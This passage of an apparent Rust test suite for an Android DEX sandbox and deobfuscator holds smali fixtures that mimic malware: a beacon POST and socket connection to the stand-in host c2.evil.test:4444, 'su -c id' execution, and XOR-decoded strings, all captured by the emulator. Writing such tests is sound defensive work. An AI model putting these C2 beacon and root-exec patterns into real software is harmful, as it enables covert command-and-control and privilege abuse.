            // Enumerate DexFile.entries() via JniVmView!
            let enum_obj = vm
                .call_method(
                    "Ldalvik/system/DexFile;",
                    "entries",
                    "()Ljava/util/Enumeration;",
                    false,
                    std::slice::from_ref(dex_file),
                )?
                .expect("Enumeration object");
            let mut classes = Vec::new();
            loop {
                let has_more = vm.call_method(
                    "Ljava/util/Enumeration;",
                    "hasMoreElements",
                    "()Z",
                    false,
                    std::slice::from_ref(&enum_obj),
                )?;
                if !matches!(has_more, Some(WireValue::Boolean(true))) {
                    break;
                }
                let item = vm
                    .call_method(
                        "Ljava/util/Enumeration;",
                        "nextElement",
                        "()Ljava/lang/Object;",
                        false,
                        std::slice::from_ref(&enum_obj),
                    )?
                    .expect("class name");
                classes.push(wire_text(&item));
            }

            // Produce a recovered DEX artifact (plus a duplicate to verify deduplication).
            let dex_bytes = b"dex\n035\0recovered-stage2-payload".to_vec();
            self.recovered
                .borrow_mut()
                .push(dexrs_plugin::EvalArtifact {
                    kind: EvalArtifactKind::DynamicDex,
                    path: "jni-recovered-stage2.dex".into(),
                    bytes: dex_bytes.clone(),
                });
            self.recovered
                .borrow_mut()
                .push(dexrs_plugin::EvalArtifact {
                    kind: EvalArtifactKind::DynamicDex,
                    path: "jni-recovered-stage2.dex".into(),
                    bytes: dex_bytes,
                });

            let summary = format!(
                "{}|cookie={}|classes={}",
                wire_text(&file_name),
                cookie_len,
                classes.join(",")
            );
            Ok(Some(WireValue::String(
                summary
                    .encode_utf16()
                    .collect::<Vec<_>>()
                    .into_boxed_slice(),
            )))
        }

        fn take_artifacts(&self) -> Vec<dexrs_plugin::EvalArtifact> {
            std::mem::take(&mut *self.recovered.borrow_mut())
        }
    }

    with_smali(
        &[
            ("W14aExtra.smali", W14A_HELPER_SMALI),
            ("W14aArt.smali", W14A_ART_SMALI),
        ],
        |p| {
            let lift = lift_fn(p);
            let apk_ctx = W13ApkCtx {
                pkg: "com.test.app".to_owned(),
                raw_resources: HashMap::new(),
                apk_entries: HashMap::new(),
            };
            let bridge = ArtDexFileBridge {
                recovered: std::cell::RefCell::new(Vec::new()),
            };
            let mut sess =
                SandboxSession::new(p, &lift, None, Some(&apk_ctx), SandboxPolicy::default())
                    .with_jni_bridge(&bridge);

            let m_call = find_method(
                p,
                "Ltest/W14aArt;",
                "callNativeInterface5",
                "(Landroid/content/Context;)Ljava/lang/String;",
            );
            let ctx_arg = WireValue::Unknown {
                ty: "Landroid/content/Context;".into(),
                receiver: false,
            };
            let rep = sess.call(&base_req(m_call, vec![ctx_arg]));
            assert_eq!(rep.response.status, EvalStatus::Returned, "{rep:?}");
            assert_eq!(
                wire_text(rep.response.value.as_ref().unwrap()),
                format!(
                    "{}|cookie=2|classes=test.W14aArt,test.W14aExtra",
                    test_app_base_apk()
                )
            );

            // Bridge artifact surfaced in SandboxReport::artifacts (deduplicated) AND session.artifacts().
            let jni_arts: Vec<_> = rep
                .artifacts
                .iter()
                .filter(|a| &*a.path == "jni-recovered-stage2.dex")
                .collect();
            assert_eq!(
                jni_arts.len(),
                1,
                "expected exactly 1 deduplicated bridge artifact, got {:?}",
                rep.artifacts
            );
            assert_eq!(jni_arts[0].kind, EvalArtifactKind::DynamicDex);
            assert!(jni_arts[0].bytes.starts_with(b"dex\n035\0"));
            assert!(
                sess.artifacts()
                    .iter()
                    .any(|a| &*a.path == "jni-recovered-stage2.dex"),
                "expected bridge artifact persisted in SandboxSession::artifacts()"
            );
        },
    )
    .expect("smali test ran");
}

#[test]
fn w14a_pure_fold_isolation_for_art_dexfile_and_activity_thread() {
    with_smali(&[("W14aArt.smali", W14A_ART_SMALI)], |p| {
        let lift = lift_fn(p);
        let facts = EvalFacts::new();
        let opts = DeobfOptions::default();

        for (name, desc) in [
            ("pureFoldActivityThread", "()Ljava/lang/String;"),
            ("pureFoldUserHandle", "()I"),
            ("pureFoldForNameDexPathList", "()Ljava/lang/Class;"),
            ("pureFoldDexFileLoad", "()Ldalvik/system/DexFile;"),
        ] {
            let mid = find_method(p, "Ltest/W14aArt;", name, desc);
            let mut ev = Evaluator::new(EvalCx {
                program: p,
                facts: &facts,
                opts: &opts,
                lift: &lift,
            });
            let out = ev.call(
                &RootCall {
                    site: mid,
                    kind: InvokeKind::Static,
                    method: mid,
                    args: Vec::new(),
                },
                &mut Fuel::new(200_000),
            );
            assert!(
                out.result.is_err(),
                "PureFold must refuse `{name}{desc}` (zero sandbox leaks), got {:?}",
                out.result
            );
        }
    })
    .expect("smali test ran");
}

// =========================================================================
// Wave 15 Track 1: Pure-Rust Sandbox Collections, Offline C2 & Process
// Sinks, and capture_calls Buffer Tap
// =========================================================================

const W15_BOX_SMALI: &str = ".class public Ltest/W15Box;
.super Ljava/lang/Object;

.field public label:Ljava/lang/String;

.method public constructor <init>(Ljava/lang/String;)V
    .registers 2
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V
    iput-object p1, p0, Ltest/W15Box;->label:Ljava/lang/String;
    return-void
.end method
";

const W15_COLLECTIONS_SMALI: &str = r#".class public Ltest/W15Collections;
.super Ljava/lang/Object;

.method public static exerciseAll()Ljava/lang/String;
    .registers 12
    new-instance v0, Ljava/lang/StringBuilder;
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V

    # LinkedHashMap storing File, JSONObject, and program W15Box object
    new-instance v1, Ljava/util/LinkedHashMap;
    invoke-direct {v1}, Ljava/util/LinkedHashMap;-><init>()V

    new-instance v2, Ljava/io/File;
    const-string v3, "/data/tmp/a.bin"
    invoke-direct {v2, v3}, Ljava/io/File;-><init>(Ljava/lang/String;)V
    const-string v3, "f"
    invoke-interface {v1, v3, v2}, Ljava/util/Map;->put(Ljava/lang/Object;Ljava/lang/Object;)Ljava/lang/Object;

    new-instance v4, Lorg/json/JSONObject;
    const-string v5, "{\"k\":7}"
    invoke-direct {v4, v5}, Lorg/json/JSONObject;-><init>(Ljava/lang/String;)V
    const-string v5, "j"
    invoke-interface {v1, v5, v4}, Ljava/util/Map;->put(Ljava/lang/Object;Ljava/lang/Object;)Ljava/lang/Object;

    new-instance v6, Ltest/W15Box;
    const-string v7, "prog"
    invoke-direct {v6, v7}, Ltest/W15Box;-><init>(Ljava/lang/String;)V
    const-string v7, "p"
    invoke-interface {v1, v7, v6}, Ljava/util/Map;->put(Ljava/lang/Object;Ljava/lang/Object;)Ljava/lang/Object;

    # Wrap in unmodifiableMap and iterate entrySet() in insertion order
    invoke-static {v1}, Ljava/util/Collections;->unmodifiableMap(Ljava/util/Map;)Ljava/util/Map;
    move-result-object v1
    invoke-interface {v1}, Ljava/util/Map;->entrySet()Ljava/util/Set;
    move-result-object v8
    invoke-interface {v8}, Ljava/util/Set;->iterator()Ljava/util/Iterator;
    move-result-object v8
    :loop_entries
    invoke-interface {v8}, Ljava/util/Iterator;->hasNext()Z
    move-result v9
    if-eqz v9, :after_entries
    invoke-interface {v8}, Ljava/util/Iterator;->next()Ljava/lang/Object;
    move-result-object v9
    check-cast v9, Ljava/util/Map$Entry;
    invoke-interface {v9}, Ljava/util/Map$Entry;->getKey()Ljava/lang/Object;
    move-result-object v10
    check-cast v10, Ljava/lang/String;
    invoke-virtual {v0, v10}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    const-string v11, "="
    invoke-virtual {v0, v11}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-interface {v9}, Ljava/util/Map$Entry;->getValue()Ljava/lang/Object;
    move-result-object v10
    const-string v11, "p"
    invoke-interface {v9}, Ljava/util/Map$Entry;->getKey()Ljava/lang/Object;
    move-result-object v9
    invoke-virtual {v11, v9}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z
    move-result v11
    if-eqz v11, :not_box
    check-cast v10, Ltest/W15Box;
    iget-object v10, v10, Ltest/W15Box;->label:Ljava/lang/String;
    invoke-virtual {v0, v10}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    goto :sep_entry
    :not_box
    invoke-virtual {v0, v10}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;
    :sep_entry
    const-string v11, ";"
    invoke-virtual {v0, v11}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    goto :loop_entries
    :after_entries

    # HashSet with duplicate File value deduplication + keySet iteration
    new-instance v8, Ljava/util/HashSet;
    invoke-direct {v8}, Ljava/util/HashSet;-><init>()V
    invoke-interface {v8, v2}, Ljava/util/Set;->add(Ljava/lang/Object;)Z
    new-instance v9, Ljava/io/File;
    const-string v10, "/data/tmp/a.bin"
    invoke-direct {v9, v10}, Ljava/io/File;-><init>(Ljava/lang/String;)V
    invoke-interface {v8, v9}, Ljava/util/Set;->add(Ljava/lang/Object;)Z
    invoke-interface {v8, v6}, Ljava/util/Set;->add(Ljava/lang/Object;)Z
    invoke-interface {v8}, Ljava/util/Set;->size()I
    move-result v9
    const-string v10, "set="
    invoke-virtual {v0, v10}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v9}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    # LinkedList deque operations
    new-instance v8, Ljava/util/LinkedList;
    invoke-direct {v8}, Ljava/util/LinkedList;-><init>()V
    const-string v9, "B"
    invoke-virtual {v8, v9}, Ljava/util/LinkedList;->addLast(Ljava/lang/Object;)V
    const-string v9, "A"
    invoke-virtual {v8, v9}, Ljava/util/LinkedList;->addFirst(Ljava/lang/Object;)V
    const-string v9, "C"
    invoke-virtual {v8, v9}, Ljava/util/LinkedList;->addLast(Ljava/lang/Object;)V
    const-string v9, "|ll="
    invoke-virtual {v0, v9}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v8}, Ljava/util/LinkedList;->peek()Ljava/lang/Object;
    move-result-object v9
    invoke-virtual {v0, v9}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;
    invoke-virtual {v8}, Ljava/util/LinkedList;->removeFirst()Ljava/lang/Object;
    invoke-virtual {v8}, Ljava/util/LinkedList;->removeLast()Ljava/lang/Object;
    move-result-object v9
    invoke-virtual {v0, v9}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;
    invoke-virtual {v8}, Ljava/util/LinkedList;->poll()Ljava/lang/Object;
    move-result-object v9
    invoke-virtual {v0, v9}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;

    # Collections helpers
    invoke-static {}, Ljava/util/Collections;->emptyList()Ljava/util/List;
    move-result-object v8
    invoke-interface {v8}, Ljava/util/List;->size()I
    move-result v8
    const-string v9, "|empty="
    invoke-virtual {v0, v9}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v8}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    const-string v9, "only"
    invoke-static {v9}, Ljava/util/Collections;->singletonList(Ljava/lang/Object;)Ljava/util/List;
    move-result-object v8
    invoke-static {v8}, Ljava/util/Collections;->unmodifiableList(Ljava/util/List;)Ljava/util/List;
    move-result-object v8
    const/4 v9, 0x0
    invoke-interface {v8, v9}, Ljava/util/List;->get(I)Ljava/lang/Object;
    move-result-object v9
    const-string v10, "|single="
    invoke-virtual {v0, v10}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v9}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method
"#;

#[test]
fn w15_track1_pure_rust_maps_sets_and_linked_list_with_android_objects() {
    with_smali(
        &[
            ("W15Box.smali", W15_BOX_SMALI),
            ("W15Collections.smali", W15_COLLECTIONS_SMALI),
        ],
        |p| {
            let lift = lift_fn(p);
            let session = FakeJdkSession::new();
            let mid = find_method(
                p,
                "Ltest/W15Collections;",
                "exerciseAll",
                "()Ljava/lang/String;",
            );
            let mut req = base_req(mid, vec![]);
            req.use_jdk_helper = true;
            let rep = eval_sandbox_report(p, &lift, Some(&session), None, SandboxRequest::new(req));
            assert_eq!(rep.response.status, EvalStatus::Returned, "{rep:?}");
            assert_eq!(
                wire_text(rep.response.value.as_ref().unwrap()),
                "f=/data/tmp/a.bin;j={\"k\":7};p=prog;set=2|ll=ACB|empty=0|single=only"
            );
            assert_eq!(
                session.opens(),
                0,
                "pure-Rust sandbox collections must perform ZERO JVM IPC"
            );
        },
    )
    .expect("smali test ran");
}

const W15_C2_SINKS_SMALI: &str = r#".class public Ltest/W15C2Sinks;
.super Ljava/lang/Object;

.method public static beaconAndExec()Ljava/lang/String;
    .registers 10
    new-instance v0, Ljava/lang/StringBuilder;
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V

    # 1. HTTP POST with headers + body and read canned mock response
    new-instance v1, Ljava/net/URL;
    const-string v2, "https://c2.evil.test/beacon"
    invoke-direct {v1, v2}, Ljava/net/URL;-><init>(Ljava/lang/String;)V
    invoke-virtual {v1}, Ljava/net/URL;->openConnection()Ljava/net/URLConnection;
    move-result-object v2
    check-cast v2, Ljava/net/HttpURLConnection;
    const-string v3, "POST"
    invoke-virtual {v2, v3}, Ljava/net/HttpURLConnection;->setRequestMethod(Ljava/lang/String;)V
    const-string v3, "X-Agent"
    const-string v4, "bot/1.0"
    invoke-virtual {v2, v3, v4}, Ljava/net/HttpURLConnection;->setRequestProperty(Ljava/lang/String;Ljava/lang/String;)V
    const/4 v3, 0x1
    invoke-virtual {v2, v3}, Ljava/net/HttpURLConnection;->setDoOutput(Z)V
    invoke-virtual {v2}, Ljava/net/HttpURLConnection;->getOutputStream()Ljava/io/OutputStream;
    move-result-object v3
    const-string v4, "id=42"
    invoke-virtual {v4}, Ljava/lang/String;->getBytes()[B
    move-result-object v4
    invoke-virtual {v3, v4}, Ljava/io/OutputStream;->write([B)V
    invoke-virtual {v3}, Ljava/io/OutputStream;->flush()V
    invoke-virtual {v3}, Ljava/io/OutputStream;->close()V

    invoke-virtual {v2}, Ljava/net/HttpURLConnection;->getResponseCode()I
    move-result v3
    invoke-virtual {v0, v3}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    const-string v4, "|"
    invoke-virtual {v0, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v2}, Ljava/net/HttpURLConnection;->getInputStream()Ljava/io/InputStream;
    move-result-object v3
    const/16 v4, 0x40
    new-array v4, v4, [B
    invoke-virtual {v3, v4}, Ljava/io/InputStream;->read([B)I
    move-result v5
    new-instance v6, Ljava/lang/String;
    const/4 v7, 0x0
    invoke-direct {v6, v4, v7, v5}, Ljava/lang/String;-><init>([BII)V
    invoke-virtual {v0, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v2}, Ljava/net/HttpURLConnection;->disconnect()V

    # 2. InetAddress.getByName("c2.evil.test")
    const-string v2, "c2.evil.test"
    invoke-static {v2}, Ljava/net/InetAddress;->getByName(Ljava/lang/String;)Ljava/net/InetAddress;
    move-result-object v2
    const-string v3, "|ip="
    invoke-virtual {v0, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v2}, Ljava/net/InetAddress;->getHostAddress()Ljava/lang/String;
    move-result-object v3
    invoke-virtual {v0, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    # 3. Socket("c2.evil.test", 4444) + write + close
    new-instance v2, Ljava/net/Socket;
    const-string v3, "c2.evil.test"
    const/16 v4, 0x115c
    invoke-direct {v2, v3, v4}, Ljava/net/Socket;-><init>(Ljava/lang/String;I)V
    invoke-virtual {v2}, Ljava/net/Socket;->getOutputStream()Ljava/io/OutputStream;
    move-result-object v3
    const-string v4, "PING"
    invoke-virtual {v4}, Ljava/lang/String;->getBytes()[B
    move-result-object v4
    invoke-virtual {v3, v4}, Ljava/io/OutputStream;->write([B)V
    invoke-virtual {v3}, Ljava/io/OutputStream;->flush()V
    invoke-virtual {v2}, Ljava/net/Socket;->close()V

    # 4. Runtime.getRuntime().exec("su -c id")
    invoke-static {}, Ljava/lang/Runtime;->getRuntime()Ljava/lang/Runtime;
    move-result-object v2
    const-string v3, "su -c id"
    invoke-virtual {v2, v3}, Ljava/lang/Runtime;->exec(Ljava/lang/String;)Ljava/lang/Process;
    move-result-object v3
    invoke-virtual {v3}, Ljava/lang/Process;->waitFor()I
    move-result v4
    const-string v5, "|rc1="
    invoke-virtual {v0, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v4}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    # 5. new ProcessBuilder("sh", "-c", "ls").start()
    const/4 v4, 0x3
    new-array v4, v4, [Ljava/lang/String;
    const/4 v5, 0x0
    const-string v6, "sh"
    aput-object v6, v4, v5
    const/4 v5, 0x1
    const-string v6, "-c"
    aput-object v6, v4, v5
    const/4 v5, 0x2
    const-string v6, "ls"
    aput-object v6, v4, v5
    new-instance v5, Ljava/lang/ProcessBuilder;
    invoke-direct {v5, v4}, Ljava/lang/ProcessBuilder;-><init>([Ljava/lang/String;)V
    invoke-virtual {v5}, Ljava/lang/ProcessBuilder;->start()Ljava/lang/Process;
    move-result-object v5
    invoke-virtual {v5}, Ljava/lang/Process;->exitValue()I
    move-result v6
    const-string v7, "|rc2="
    invoke-virtual {v0, v7}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v6}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method
"#;

#[test]
fn w15_track1_offline_c2_http_dns_socket_and_process_exec_sinks() {
    with_smali(&[("W15C2Sinks.smali", W15_C2_SINKS_SMALI)], |p| {
        let lift = lift_fn(p);
        let mid = find_method(
            p,
            "Ltest/W15C2Sinks;",
            "beaconAndExec",
            "()Ljava/lang/String;",
        );
        let policy = SandboxPolicy::default().with_http_mocks(vec![EvalHttpMock {
            url_prefix: "https://c2.evil.test/beacon".into(),
            status: 200,
            body: br#"{"cmd":"ping"}"#.to_vec(),
        }]);
        let mut sess = SandboxSession::new(p, &lift, None, None, policy);
        let rep = sess.call(&base_req(mid, vec![]));
        assert_eq!(rep.response.status, EvalStatus::Returned, "{rep:?}");
        assert_eq!(
            wire_text(rep.response.value.as_ref().unwrap()),
            r#"200|{"cmd":"ping"}|ip=198.51.100.1|rc1=0|rc2=0"#
        );

        assert_eq!(
            rep.events.len(),
            5,
            "expected 5 captured events: {:?}",
            rep.events
        );
        assert_eq!(sess.events().len(), 5);

        // 1. HttpRequest
        let http_ev = &rep.events[0];
        assert_eq!(http_ev.kind, EvalEventKind::HttpRequest);
        assert_eq!(&*http_ev.target, "https://c2.evil.test/beacon");
        assert!(http_ev.detail.contains("POST"), "{}", http_ev.detail);
        assert!(
            http_ev.detail.contains("X-Agent: bot/1.0"),
            "{}",
            http_ev.detail
        );
        assert_eq!(http_ev.body.as_deref(), Some(&b"id=42"[..]));

        // 2. DnsLookup
        let dns_ev = &rep.events[1];
        assert_eq!(dns_ev.kind, EvalEventKind::DnsLookup);
        assert_eq!(&*dns_ev.target, "c2.evil.test");

        // 3. SocketConnect
        let sock_ev = &rep.events[2];
        assert_eq!(sock_ev.kind, EvalEventKind::SocketConnect);
        assert_eq!(&*sock_ev.target, "c2.evil.test:4444");
        assert_eq!(sock_ev.body.as_deref(), Some(&b"PING"[..]));

        // 4. Runtime.exec("su -c id")
        let exec1 = &rep.events[3];
        assert_eq!(exec1.kind, EvalEventKind::ProcessExec);
        assert_eq!(&*exec1.target, "su");
        assert_eq!(&*exec1.detail, "su -c id");

        // 5. ProcessBuilder("sh", "-c", "ls").start()
        let exec2 = &rep.events[4];
        assert_eq!(exec2.kind, EvalEventKind::ProcessExec);
        assert_eq!(&*exec2.target, "sh");
        assert_eq!(&*exec2.detail, "sh -c ls");
    })
    .expect("smali test ran");
}

const W15_CAPTURE_TAP_SMALI: &str = r#".class public Ltest/W15Tap;
.super Ljava/lang/Object;

.method public static xorDecode([BI)[B
    .registers 6
    array-length v0, p0
    new-array v1, v0, [B
    const/4 v2, 0x0
    :loop
    if-ge v2, v0, :done
    aget-byte v3, p0, v2
    xor-int/2addr v3, p1
    int-to-byte v3, v3
    aput-byte v3, v1, v2
    add-int/lit8 v2, v2, 0x1
    goto :loop
    :done
    return-object v1
.end method

.method public static runDecoder()Ljava/lang/String;
    .registers 4
    # Base64 of ("SECRET" XOR 0x5A) = [0x09, 0x1F, 0x19, 0x08, 0x1F, 0x0E] -> "CR8ZCB8O"
    const-string v0, "CR8ZCB8O"
    const/4 v1, 0x0
    invoke-static {v0, v1}, Landroid/util/Base64;->decode(Ljava/lang/String;I)[B
    move-result-object v2
    const/16 v3, 0x5a
    invoke-static {v2, v3}, Ltest/W15Tap;->xorDecode([BI)[B
    move-result-object v2
    new-instance v3, Ljava/lang/String;
    invoke-direct {v3, v2}, Ljava/lang/String;-><init>([B)V
    return-object v3
.end method
"#;

#[test]
fn w15_track1_capture_calls_taps_intermediate_cipher_and_decoder_buffers() {
    with_smali(&[("W15Tap.smali", W15_CAPTURE_TAP_SMALI)], |p| {
        let lift = lift_fn(p);
        let mid = find_method(p, "Ltest/W15Tap;", "runDecoder", "()Ljava/lang/String;");
        let req = SandboxRequest::new(base_req(mid, vec![])).with_capture_calls(vec![
            "Base64.decode".to_owned(),
            "Ltest/W15Tap;->xorDecode".to_owned(),
        ]);
        let rep = eval_sandbox_report(p, &lift, None, None, req);
        assert_eq!(rep.response.status, EvalStatus::Returned, "{rep:?}");
        assert_eq!(wire_text(rep.response.value.as_ref().unwrap()), "SECRET");

        assert_eq!(
            rep.events.len(),
            2,
            "expected 2 tapped calls: {:?}",
            rep.events
        );

        let b64_ev = &rep.events[0];
        assert_eq!(b64_ev.kind, EvalEventKind::CallCapture);
        assert_eq!(
            &*b64_ev.target,
            "Landroid/util/Base64;->decode(Ljava/lang/String;I)[B"
        );
        assert!(b64_ev.detail.contains("\"CR8ZCB8O\""), "{}", b64_ev.detail);
        assert!(b64_ev.detail.contains("[B[6]"), "{}", b64_ev.detail);
        assert_eq!(
            b64_ev.body.as_deref(),
            Some(&[0x09u8, 0x1F, 0x19, 0x08, 0x1F, 0x0E][..])
        );

        let xor_ev = &rep.events[1];
        assert_eq!(xor_ev.kind, EvalEventKind::CallCapture);
        assert_eq!(&*xor_ev.target, "Ltest/W15Tap;->xorDecode([BI)[B");
        assert!(xor_ev.detail.contains("90"), "{}", xor_ev.detail);
        assert_eq!(xor_ev.body.as_deref(), Some(&b"SECRET"[..]));
    })
    .expect("smali test ran");
}

const W15_PURE_FOLD_ISOLATION_SMALI: &str = r#".class public Ltest/W15PureFold;
.super Ljava/lang/Object;

.method public static useHashMap()I
    .registers 2
    new-instance v0, Ljava/util/HashMap;
    invoke-direct {v0}, Ljava/util/HashMap;-><init>()V
    invoke-virtual {v0}, Ljava/util/HashMap;->size()I
    move-result v1
    return v1
.end method

.method public static useHashSet()I
    .registers 2
    new-instance v0, Ljava/util/HashSet;
    invoke-direct {v0}, Ljava/util/HashSet;-><init>()V
    invoke-virtual {v0}, Ljava/util/HashSet;->size()I
    move-result v1
    return v1
.end method

.method public static useLinkedList()I
    .registers 2
    new-instance v0, Ljava/util/LinkedList;
    invoke-direct {v0}, Ljava/util/LinkedList;-><init>()V
    invoke-virtual {v0}, Ljava/util/LinkedList;->size()I
    move-result v1
    return v1
.end method

.method public static useCollectionsEmpty()I
    .registers 2
    invoke-static {}, Ljava/util/Collections;->emptyMap()Ljava/util/Map;
    move-result-object v0
    invoke-interface {v0}, Ljava/util/Map;->size()I
    move-result v1
    return v1
.end method

.method public static useUrl()Ljava/lang/String;
    .registers 2
    new-instance v0, Ljava/net/URL;
    const-string v1, "https://c2.evil.test/"
    invoke-direct {v0, v1}, Ljava/net/URL;-><init>(Ljava/lang/String;)V
    invoke-virtual {v0}, Ljava/net/URL;->getHost()Ljava/lang/String;
    move-result-object v1
    return-object v1
.end method

.method public static useInetAddress()Ljava/lang/String;
    .registers 2
    const-string v0, "c2.evil.test"
    invoke-static {v0}, Ljava/net/InetAddress;->getByName(Ljava/lang/String;)Ljava/net/InetAddress;
    move-result-object v0
    invoke-virtual {v0}, Ljava/net/InetAddress;->getHostAddress()Ljava/lang/String;
    move-result-object v1
    return-object v1
.end method

.method public static useSocket()Z
    .registers 3
    new-instance v0, Ljava/net/Socket;
    const-string v1, "c2.evil.test"
    const/16 v2, 0x50
    invoke-direct {v0, v1, v2}, Ljava/net/Socket;-><init>(Ljava/lang/String;I)V
    invoke-virtual {v0}, Ljava/net/Socket;->isConnected()Z
    move-result v1
    return v1
.end method

.method public static useRuntimeExec()I
    .registers 2
    invoke-static {}, Ljava/lang/Runtime;->getRuntime()Ljava/lang/Runtime;
    move-result-object v0
    const-string v1, "id"
    invoke-virtual {v0, v1}, Ljava/lang/Runtime;->exec(Ljava/lang/String;)Ljava/lang/Process;
    move-result-object v0
    invoke-virtual {v0}, Ljava/lang/Process;->exitValue()I
    move-result v1
    return v1
.end method

.method public static useProcessBuilder()I
    .registers 3
    const/4 v0, 0x1
    new-array v0, v0, [Ljava/lang/String;
    const/4 v1, 0x0
    const-string v2, "ls"
    aput-object v2, v0, v1
    new-instance v1, Ljava/lang/ProcessBuilder;
    invoke-direct {v1, v0}, Ljava/lang/ProcessBuilder;-><init>([Ljava/lang/String;)V
    invoke-virtual {v1}, Ljava/lang/ProcessBuilder;->start()Ljava/lang/Process;
    move-result-object v0
    invoke-virtual {v0}, Ljava/lang/Process;->exitValue()I
    move-result v1
    return v1
.end method
"#;

#[test]
fn w15_track1_pure_fold_isolation_for_maps_c2_sinks_and_capture_calls() {
    with_smali(
        &[("W15PureFold.smali", W15_PURE_FOLD_ISOLATION_SMALI)],
        |p| {
            let lift = lift_fn(p);
            let facts = EvalFacts::new();
            let opts = DeobfOptions::default();

            for (name, desc) in [
                ("useHashMap", "()I"),
                ("useHashSet", "()I"),
                ("useLinkedList", "()I"),
                ("useCollectionsEmpty", "()I"),
                ("useUrl", "()Ljava/lang/String;"),
                ("useInetAddress", "()Ljava/lang/String;"),
                ("useSocket", "()Z"),
                ("useRuntimeExec", "()I"),
                ("useProcessBuilder", "()I"),
            ] {
                let mid = find_method(p, "Ltest/W15PureFold;", name, desc);
                let mut ev = Evaluator::new(EvalCx {
                    program: p,
                    facts: &facts,
                    opts: &opts,
                    lift: &lift,
                });
                // Even if someone sets capture_calls / http_mocks on a PureFold evaluator,
                // PureFold must still refuse every sandbox collection / C2 / process sink!
                ev.set_sandbox_policy(
                    SandboxPolicy::default()
                        .with_capture_calls(vec!["W15PureFold".to_owned()])
                        .with_http_mocks(vec![EvalHttpMock {
                            url_prefix: "".into(),
                            status: 200,
                            body: b"nope".to_vec(),
                        }]),
                );
                let out = ev.call(
                    &RootCall {
                        site: mid,
                        kind: InvokeKind::Static,
                        method: mid,
                        args: Vec::new(),
                    },
                    &mut Fuel::new(200_000),
                );
                assert!(
                    out.result.is_err(),
                    "PureFold must refuse `{name}{desc}` (zero sandbox leaks), got {:?}",
                    out.result
                );
            }
        },
    )
    .expect("smali test ran");
}

// =========================================================================
// Wave 15 Blind-Audit Regression Tests (CRITICAL 1, MAJOR 4/5/7, MINOR 11/12)
// =========================================================================

const W15_AUDIT_HTTP_SOCKET_SMALI: &str = r#".class public Ltest/W15AuditNet;
.super Ljava/lang/Object;

# Exercises addRequestProperty / setRequestProperty bounds (4 KiB per value, 16 KiB total)
# and 4 KiB byte-by-byte writes after connect() on both HttpURLConnection and Socket.
.method public static exerciseHeadersAndByteWrites()I
    .registers 9
    new-instance v0, Ljava/net/URL;
    const-string v1, "https://c2.audit.test/upload"
    invoke-direct {v0, v1}, Ljava/net/URL;-><init>(Ljava/lang/String;)V
    invoke-virtual {v0}, Ljava/net/URL;->openConnection()Ljava/net/URLConnection;
    move-result-object v0
    check-cast v0, Ljava/net/HttpURLConnection;

    const-string v1, "POST"
    invoke-virtual {v0, v1}, Ljava/net/HttpURLConnection;->setRequestMethod(Ljava/lang/String;)V

    # Build a 64-byte chunk "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
    const-string v1, "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
    const-string v2, "X-Pad"
    const/4 v3, 0x0
    const/16 v4, 0x64
    :pad_loop
    if-ge v3, v4, :pad_done
    invoke-virtual {v0, v2, v1}, Ljava/net/HttpURLConnection;->addRequestProperty(Ljava/lang/String;Ljava/lang/String;)V
    add-int/lit8 v3, v3, 0x1
    goto :pad_loop
    :pad_done

    # Also add 8 distinct keys each with a ~4 KiB value to test the 16 KiB cumulative cap.
    new-instance v5, Ljava/lang/StringBuilder;
    invoke-direct {v5}, Ljava/lang/StringBuilder;-><init>()V
    const/4 v3, 0x0
    const/16 v4, 0x40
    :big_val_loop
    if-ge v3, v4, :big_val_done
    invoke-virtual {v5, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
